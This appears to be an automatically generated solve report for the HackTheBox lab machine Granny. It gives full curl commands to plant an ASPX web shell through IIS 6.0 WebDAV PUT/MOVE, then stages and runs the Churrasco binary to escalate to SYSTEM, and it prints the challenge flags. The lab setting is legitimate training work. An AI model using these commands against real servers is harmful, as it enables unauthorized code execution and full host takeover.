# Granny (HTB machine 14)

- **Difficulty** 32 (Easy), Windows
- **Started** 2026-11-26T10:19:51Z, IP `10.129.95.234`
- **ArTeX task** 25
- **User flag** `700c5dc163014e22b3e408f8703f67d1` — accepted
- **Root flag** `aa4beed1c0584445ab463a6747bd06e9` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 85 blobs referencing `10.129.95.234`.
- ArTeX task `25`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Unauthenticated IIS 6.0 WebDAV accepts PUT of arbitrary files and MOVE to .aspx, giving remote code execution as NT AUTHORITY\\NETWORK SERVICE on 10.129.95.234. (finding #46, `Unrestricted File Upload / WebDAV RCE`)
  - **high** — Churrasco token-kidnapping on Windows Server 2003 escalates the IIS 6 NETWORK SERVICE worker to NT AUTHORITY\\SYSTEM, allowing root.txt to be read. (finding #47, `Local Privilege Escalation (Token Kidnapping / SeImpersonate)`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.95.234 (HTB "Granny"), TCP port 80, Microsoft-IIS/6.0 (nmap: 80/tcp open http Microsoft IIS httpd 6.0, OS Windows). (finding #46)
- Affected endpoints: / and all WebDAV-writable paths under the default web root C:\Inetpub\wwwroot. (finding #46)
- Affected methods: PUT, MOVE (and by extension COPY, DELETE, MKCOL), advertised in Public/Allow without authentication. (finding #46)
- Software: IIS 6.0 / Windows Server 2003 with WebDAV (DAV: 1, 2) and FrontPage Server Extensions (MS-Author-Via: MS-FP/4.0,DAV) enabled. (finding #46)
- Asset: 10.129.95.234 — Microsoft IIS httpd 6.0, Windows Server 2003 (nmap reports Microsoft-IIS/6.0, OS Windows). (finding #47)
- Endpoint/precondition: any process execution context holding SeImpersonatePrivilege on the host — here the IIS 6 worker running as NT AUTHORITY\NETWORK SERVICE, reached via /shell.aspx?c=<cmd> (itself planted with PUT /shell.txt + MOVE → /shell.aspx, finding #46). (finding #47)
- Binary: C:\Inetpub\wwwroot\churrasco.exe (Churrasco, PE32 console x86, 31,232 bytes, UPX-compressed). (finding #47)
- Version caveat: the token-kidnapping behavior is a host-patch-level issue on Windows Server 2003; the exact patch level was not enumerated (no systeminfo/wmic qfe output captured) — *needs further confirmation* if precise patch attribution is required. (finding #47)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #46 (critical, `Unrestricted File Upload / WebDAV RCE`) — Unauthenticated IIS 6.0 WebDAV accepts PUT of arbitrary files and MOVE to .aspx, giving remote code execution as NT AUTHORITY\\NETWORK SERVICE on 10.129.95.234.**
- **Enumeration / affected scope:** (1) Asset: 10.129.95.234 (HTB "Granny"), TCP port 80, Microsoft-IIS/6.0 (nmap: 80/tcp open http Microsoft IIS httpd 6.0, OS Windows). (2) Affected endpoints: / and all WebDAV-writable paths under the default web root C:\Inetpub\wwwroot. (3) Affected methods: PUT, MOVE (and by extension COPY, DELETE, MKCOL), advertised in Public/Allow without authentication. (4) Software: IIS 6.0 / Windows Server 2003 with WebDAV (DAV: 1, 2) and FrontPage Server Extensions (MS-Author-Via: MS-FP/4.0,DAV) enabled.
- **Attack path:** The IIS 6.0 web server on 10.129.95.234:80 runs WebDAV enabled with no authentication and no write restrictions, and honours the MOVE method. Any unauthenticated client can PUT an arbitrary file into C:\Inetpub\wwwroot and then MOVE it to a server-executable extension (.aspx), yielding remote code execution in the context of NT AUTHORITY\NETWORK SERVICE.
- **Key reproduction steps:** (1) Confirm WebDAV and the writable method set (no auth needed): curl -s -i --noproxy '*' -X OPTIONS http://10.129.95.234/ Expect HTTP/1.1 200 OK, Server: Microsoft-IIS/6.0, DAV: 1, 2, and PUT/MOVE in Public. (2) Write the ASPX command shell locally (shell.aspx) containing <%@ Page Language="C#" %><% System.Diagnostics.Process p = ...; p.StartInfo.FileName="cmd.exe"; p.StartInfo.Arguments="/c " + Request["c"]; ... Response.Write(p.StandardOutput.ReadToEnd()); %>. (3) Upload it with a non-executable extension: curl -s -i --noproxy '*' -X PUT -T shell.aspx "http://10.129.95.234/shell.txt" → HTTP/1.1 201 Created, Location: http://10.129.95.234/shell.txt. (4) Rename it to an executable extension with WebDAV MOVE: curl -s -i --noproxy '*' -X MOVE -H "Destination: http://10.129.95.234/shell.aspx" "http://10.129.95.234/shell.txt" → HTTP/1.1 201 Created, Location: http://10.129.95.234/shell.aspx. (5) Execute commands: curl -s --noproxy '*' "http://10.129.95.234/shell.aspx?c=whoami" → nt authority\network service. curl -s --noproxy '*' "http://10.129.95.234/shell.aspx?c=type C:\Documents and Settings\Lakis\Desktop\user.txt" (and the Administrator desktop for root.txt) reads the flags. (6) Optional escalation (finding #47): upload churrasco.exe the same way and run churrasco.exe -d "cmd /c ..." to obtain a SYSTEM token.
- **Outcome / measured impact:** 2 of 2 target flags obtained end-to-end through this RCE chain: user.txt = <hex omitted>, root.txt = <hex omitted> (root.txt after the separate token-kidnapping escalation, finding #47). Command execution confirmed live: GET /shell.aspx?c=whoami → nt authority\network service (1 of 1 execution attempts returned the real account name; 0 failed). Write-restriction bypass measured: 1 of 1 direct PUT of a .exe was rejected (HTTP/1.1 404 Not Found), while PUT as .txt + MOVE to .exe/.aspx both succeeded (HTTP/1.1 201 Created) — i.e. the extension filter blocked the naive form and was fully defeated by the two-request form. A 31,232-byte binary landed in C:\Inetpub\wwwroot and was byte-size verified via dir. Reach: C:\Documents and Settings enumerated over HTTP, showing users Administrator, All Users, Lakis. Proof basis: executed live against the target during this engagement (not lab, not static).

**Finding #47 (high, `Local Privilege Escalation (Token Kidnapping / SeImpersonate)`) — Churrasco token-kidnapping on Windows Server 2003 escalates the IIS 6 NETWORK SERVICE worker to NT AUTHORITY\\SYSTEM, allowing root.txt to be read.**
- **Enumeration / affected scope:** (1) Asset: 10.129.95.234 — Microsoft IIS httpd 6.0, Windows Server 2003 (nmap reports Microsoft-IIS/6.0, OS Windows). (2) Endpoint/precondition: any process execution context holding SeImpersonatePrivilege on the host — here the IIS 6 worker running as NT AUTHORITY\NETWORK SERVICE, reached via /shell.aspx?c=<cmd> (itself planted with PUT /shell.txt + MOVE → /shell.aspx, finding #46). (3) Binary: C:\Inetpub\wwwroot\churrasco.exe (Churrasco, PE32 console x86, 31,232 bytes, UPX-compressed). (4) Version caveat: the token-kidnapping behavior is a host-patch-level issue on Windows Server 2003; the exact patch level was not enumerated (no systeminfo/wmic qfe output captured) — *needs further confirmation* if precise patch attribution is required.
- **Attack path:** On HTB Granny (10.129.95.234, Microsoft IIS 6.0 on Windows Server 2003), the ASPX web shell uploaded through the WebDAV PUT/MOVE flaw executed as NT AUTHORITY\NETWORK SERVICE. Running churrasco.exe from that context performed token kidnapping against the Rpcss service and executed an arbitrary command with a stolen NT AUTHORITY\SYSTEM token. This converted the low-privilege IIS worker account into full local SYSTEM, and both HTB flags (user.txt, root.txt) were read.
- **Key reproduction steps:** (1) Confirm the starting identity and the access boundary: curl -s --noproxy '*' "http://10.129.95.234/shell.aspx?c=whoami" # -> nt authority\network service curl -s --noproxy '*' "http://10.129.95.234/shell.aspx?c=type%20%22C%3A%5CDocuments%20and%20Settings%5CLakis%5CDesktop%5Cuser.txt%22%202%3E%261" # -> Access is denied. (2) Fetch Churrasco (Re4son mirror) and validate it is a 32-bit PE: curl -sL -m 30 --noproxy '*' -o churrasco.exe \ "https://raw.githubusercontent.com/Re4son/Churrasco/master/churrasco.exe" file churrasco.exe # PE32 executable (console) Intel 80386, for MS Windows, UPX compressed ls -l churrasco.exe # 31232 Note: a direct PUT of the .exe is rejected by IIS 6 WebDAV (HTTP/1.1 404 Not Found), so the binary is staged as .txt and renamed with MOVE. (3) Stage the binary into the web root (C:\Inetpub\wwwroot): curl -s -i --noproxy '*' -X PUT -T churrasco.exe "http://10.129.95.234/churrasco.txt" # -> HTTP/1.1 201 Created curl -s -i --noproxy '*' -X MOVE \ "http://10.129.95.234/churrasco.txt" # -> HTTP/1.1 201 Created curl -s --noproxy '*' "http://10.129.95.234/shell.aspx?c=dir%20%22C%3A%5CInetpub%5Cwwwroot%5Cchurrasco.exe%22%202%3E%261" # -> 11/26/2026 12:21 PM 31,232 churrasco.exe (4) Escalate and read the flags (each -d payload runs as SYSTEM inside cmd.exe): curl -s --noproxy '*' "http://10.129.95.234/shell.aspx?c=C%3A%5CInetpub%5Cwwwroot%5Cchurrasco.exe%20-d%20%22cmd.exe%20%2Fc%20whoami%22" # -> nt authority\system curl -s --noproxy '*' "http://10.129.95.234/shell.aspx?c=C%3A%5CInetpub%5Cwwwroot%5Cchurrasco.exe%20-d%20%22cmd.exe%20%2Fc%20type%20C%3A%5CDOCUME~1%5CLakis%5CDesktop%5Cuser.txt%22" # -> <hex omitted> curl -s --noproxy '*' "http://10.129.95.234/shell.aspx?c=C%3A%5CInetpub%5Cwwwroot%5Cchurrasco.exe%20-d%20%22cmd.exe%20%2Fc%20type%20C%3A%5CDOCUME~1%5CAdministrator%5CDesktop%5Croot.txt%22" # -> <hex omitted>
- **Outcome / measured impact:** 3 of 3 commands launched through churrasco.exe -d "cmd.exe /c ..." took effect under the SYSTEM token: <redacted> → nt authority\system; type ...\Lakis\Desktop\user.txt → flag value; type ...\Administrator\Desktop\root.txt → flag value. 2 of 2 flags obtained (<hex omitted> = root.txt, <hex omitted> = user.txt). Boundary confirmation: 1 of 1 baseline reads as the web-shell identity failed — type "C:\Documents and Settings\Lakis\Desktop\user.txt" returned exactly Access is denied. — and whoami in the same shell returned nt authority\network service. Proof basis: executed live against the target; raw command output captured in the worker trace (steps 12176, 12230) and persisted to /app/data/tasks/25/i337/flags_verify.txt.

### Privilege escalation

- **Finding #46 (critical) — Unauthenticated IIS 6.0 WebDAV accepts PUT of arbitrary files and MOVE to .aspx, giving remote code execution as NT AUTHORITY\\NETWORK SERVICE on 10.129.95.234.:** The IIS 6.0 web server on 10.129.95.234:80 runs WebDAV enabled with no authentication and no write restrictions, and honours the MOVE method. Any unauthenticated client can PUT an arbitrary file into C:\Inetpub\wwwroot and then MOVE it to a server-executable extension (.aspx), yielding remote code execution in the context of NT AUTHORITY\NETWORK SERVICE.
- **Finding #47 (high) — Churrasco token-kidnapping on Windows Server 2003 escalates the IIS 6 NETWORK SERVICE worker to NT AUTHORITY\\SYSTEM, allowing root.txt to be read.:** On HTB Granny (10.129.95.234, Microsoft IIS 6.0 on Windows Server 2003), the ASPX web shell uploaded through the WebDAV PUT/MOVE flaw executed as NT AUTHORITY\NETWORK SERVICE. Running churrasco.exe from that context performed token kidnapping against the Rpcss service and executed an arbitrary command with a stolen NT AUTHORITY\SYSTEM token. This converted the low-privilege IIS worker account into full local SYSTEM, and both HTB flags (user.txt, root.txt) were read.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 14).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=25` has status `done`, completed `2026-11-26T10:25:23.848572+00:00`.
- Findings recorded for this task: 2 (finding IDs #46, #47).

### Source references

- Queue entry: `notes/queue.json` (id 14, slug `granny-14`, state `solved`, retired `true`).
- Task record: `data/tasks/25/` (8 files; task name `HTB Granny (10.129.95.234)`).
- Local ARTEX task DB findings: #46, #47.
- Captured transcripts: `data/transcripts/conv-47.jsonl`, `data/transcripts/conv-48.jsonl`, `data/transcripts/exp25-planner.jsonl`, `data/transcripts/exp25-worker-i337.jsonl`, `data/transcripts/exp25-worker-i344.jsonl`, `data/transcripts/exp25-worker-i346.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 85 blobs referencing `10.129.95.234`.
- Historical ARTEX run log: `.work/logs/box-14.log` (main checkout).
